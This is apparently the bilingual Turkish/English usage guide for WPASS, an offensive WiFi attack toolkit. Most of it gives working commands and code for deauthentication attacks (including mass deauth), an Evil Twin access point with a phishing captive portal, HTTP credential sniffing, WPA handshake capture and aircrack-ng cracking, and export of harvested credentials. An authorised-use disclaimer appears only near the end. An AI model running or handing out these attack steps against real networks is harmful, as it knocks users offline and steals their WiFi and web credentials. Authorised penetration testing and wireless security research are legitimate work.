# WPASS - Kullanım Kılavuzu / Usage Guide

## 📖 İçindekiler / Table of Contents

1. [Kurulum / Installation](#kurulum--installation)
2. [Temel Kullanım / Basic Usage](#temel-kullanım--basic-usage)
3. [Özellikler / Features](#özellikler--features)
4. [Saldırı Senaryoları / Attack Scenarios](#saldırı-senaryoları--attack-scenarios)
5. [Sorun Giderme / Troubleshooting](#sorun-giderme--troubleshooting)

---

## Kurulum / Installation

### Otomatik Kurulum (Automatic Installation)

```bash
# Repository'yi klonlayın
git clone <repository-url>
cd WPASS

# Kurulum scriptini çalıştırın
chmod +x install.sh
sudo ./install.sh
```

### Manuel Kurulum (Manual Installation)

```bash
# Sistem paketlerini yükleyin
sudo apt update
sudo apt install -y python3 python3-pip aircrack-ng hostapd dnsmasq apache2 php

# Python bağımlılıklarını yükleyin
pip3 install -r requirements.txt

# Dizinleri oluşturun
mkdir -p logs
```

---

## Temel Kullanım / Basic Usage

### 1. Otomatik Mod (Automated Mode)

Tüm saldırı adımlarını otomatik olarak gerçekleştirir:

```bash
sudo python3 wpass.py --auto
```

**Adımlar:**
1. WiFi ağlarını tarar
2. Hedef ağı seçmenizi ister
3. Deauth saldırısı başlatır
4. Evil Twin AP oluşturur
5. Paket yakalama ve credential harvesting başlar

### 2. Manuel Mod (Manual Mode)

Her adımı manuel olarak kontrol etmenizi sağlar:

```bash
sudo python3 wpass.py --manual
```

**Menü Seçenekleri:**
- `[1]` Ağları Tara
- `[2]` Deauth Saldırısı Başlat
- `[3]` Evil Twin AP Başlat
- `[4]` Paket Yakalamayı Başlat
- `[5]` Yakalanan Credential'ları Görüntüle
- `[0]` Çıkış

### 3. Sadece Tarama (Scan Only)

Sadece çevredeki WiFi ağlarını tarar:

```bash
sudo python3 wpass.py --scan-only
```

---

## Özellikler / Features

### 1. WiFi Network Scanner

Çevredeki tüm WiFi ağlarını tarar ve bilgilerini gösterir:

- SSID (Ağ Adı)
- BSSID (MAC Adresi)
- Kanal
- Sinyal Gücü
- Şifreleme Tipi

### 2. Deauthentication Attack

Hedef ağdan istemcileri düşürür:

**Broadcast Deauth:**
```python
# Tüm istemcileri hedef alır
deauther.attack(target_bssid, duration=60)
```

**Targeted Deauth:**
```python
# Belirli bir istemciyi hedef alır
deauther.targeted_attack(target_bssid, client_mac, duration=60)
```

### 3. Evil Twin AP

Sahte erişim noktası oluşturur:

- Hedef ağın SSID'sini kopyalar
- Aynı kanalı kullanır
- Captive portal ile credential toplama
- DHCP ve DNS servisleri

### 4. Packet Sniffer

Network trafiğini yakalar:

- HTTP credential sniffing
- DNS query logging
- WPA handshake capture
- Traffic analysis

### 5. Credential Harvester

Yakalanan kimlik bilgilerini işler:

- HTTP POST data extraction
- Captive portal form processing
- Otomatik loglama
- CSV export desteği

---

## Saldırı Senaryoları / Attack Scenarios

### Senaryo 1: Temel Evil Twin Saldırısı

```bash
# 1. Programı başlat
sudo python3 wpass.py --manual

# 2. Ağları tara (Seçenek 1)
# Hedef ağı seç

# 3. Deauth saldırısı başlat (Seçenek 2)
# 60 saniye bekle

# 4. Evil Twin AP başlat (Seçenek 3)
# AP başlatıldı, captive portal aktif

# 5. Sniffing başlat (Seçenek 4)
# Credential'lar otomatik olarak yakalanacak

# 6. Yakalanan credential'ları görüntüle (Seçenek 5)
```

### Senaryo 2: Hızlı Otomatik Saldırı

```bash
sudo python3 wpass.py --auto

# Hedef ağı seçin
# Enter'a basarak adımlar arasında ilerleyin
# Credentials otomatik olarak logs/captured_creds.txt dosyasına kaydedilir
```

### Senaryo 3: WPA Handshake Yakalama

```python
# Python script olarak kullanım
from modules.sniffer import PacketSniffer
from modules.deauth import DeauthAttacker

# Deauth ile handshake tetikle
deauther = DeauthAttacker('wlan0mon')
deauther.attack(target_bssid, duration=10)

# Handshake yakala
sniffer = PacketSniffer('wlan0mon')
pcap_file = sniffer.sniff_handshake(target_bssid, duration=60)

# Handshake cracking (aircrack-ng ile)
# aircrack-ng -w wordlist.txt handshake.cap
```

---

## Captive Portal Kullanımı

### Portal Özellikleme

1. **Web dosyalarını düzenle:**
   - `web/index.html` - Portal arayüzü
   - `web/style.css` - Portal stilleri
   - `web/script.js` - İstemci tarafı logic

2. **SSID'yi dinamik göster:**
   ```javascript
   // URL parametresi ile SSID geçir
   http://192.168.1.1/index.html?ssid=TargetNetwork
   ```

3. **Yakalanan credential'ları kontrol et:**
   ```bash
   # Text log
   cat logs/captured_creds.txt
   
   # JSON format
   cat /tmp/wpass_credentials.json
   ```

---

## Sorun Giderme / Troubleshooting

### Problem: Monitor mode etkinleştirilemiyor

**Çözüm:**
```bash
# Mevcut süreçleri öldür
sudo airmon-ng check kill

# Manuel olarak monitor mode etkinleştir
sudo airmon-ng start wlan0
```

### Problem: hostapd başlamıyor

**Çözüm:**
```bash
# NetworkManager'ı durdur
sudo systemctl stop NetworkManager

# Conflicting process'leri öldür
sudo killall hostapd dnsmasq

# Yeniden dene
```

### Problem: Captive portal görünmüyor

**Çözüm:**
```bash
# Apache durumunu kontrol et
sudo systemctl status apache2

# Web dosyalarını kontrol et
ls -la /var/www/html/wpass/

# iptables kurallarını kontrol et
sudo iptables -t nat -L
```

### Problem: Credential'lar yakalanmıyor

**Çözüm:**
```bash
# Interface'in doğru modda olduğunu doğrula
iwconfig

# Paket yakalamayı manuel test et
sudo tcpdump -i wlan0mon -n

# Log dosyası izinlerini kontrol et
ls -la logs/
```

---

## İleri Seviye Kullanım / Advanced Usage

### Özel Paket Filtreleme

```python
from modules.sniffer import PacketSniffer

sniffer = PacketSniffer('wlan0mon')

# Sadece HTTP trafiği
sniffer.start_sniffing(filter_str="tcp port 80")

# Belirli bir IP'ye giden trafik
sniffer.start_sniffing(filter_str="dst host 192.168.1.100")
```

### Toplu Deauth Saldırısı

```python
from modules.deauth import DeauthAttacker

deauther = DeauthAttacker('wlan0mon')

# Birden fazla AP'ye saldır
target_bssids = ['AA:BB:CC:DD:EE:FF', '11:22:33:44:55:66']
deauther.mass_deauth(target_bssids, duration=120)
```

### CSV Export

```python
from modules.harvester import CredentialHarvester

harvester = CredentialHarvester()
# ... credential yakalama ...

# CSV olarak export et
harvester.export_to_csv('results.csv')
```

---

## Güvenlik ve Etik Kullanım

### ⚠️ ÖNEMLİ UYARILAR

1. **Sadece kendi ağlarınızda test edin**
2. **Yazılı izin almadan kullanmayın**
3. **Yasal sonuçlarından siz sorumlusunuz**
4. **Test sonrası tüm logları silin**
5. **İzole test ortamı kullanın**

### Test Sonrası Temizlik

```bash
# Monitor mode'u kapat
sudo airmon-ng stop wlan0mon

# NetworkManager'ı başlat
sudo systemctl start NetworkManager

# Logları temizle
rm -f logs/*
rm -f /tmp/wpass_*

# iptables kurallarını temizle
sudo iptables -F
sudo iptables -t nat -F
```

---

## Katkıda Bulunma / Contributing

Bu proje eğitim amaçlıdır. Geliştirme önerileri için pull request gönderin.

### Geliştirme Alanları

- [ ] WPA3 desteği
- [ ] Gelişmiş phishing template'leri
- [ ] Otomatik handshake cracking
- [ ] Web dashboard
- [ ] Real-time monitoring

---

## Lisans / License

Educational purposes only - Use at your own risk

**Developed for authorized penetration testing and security research**
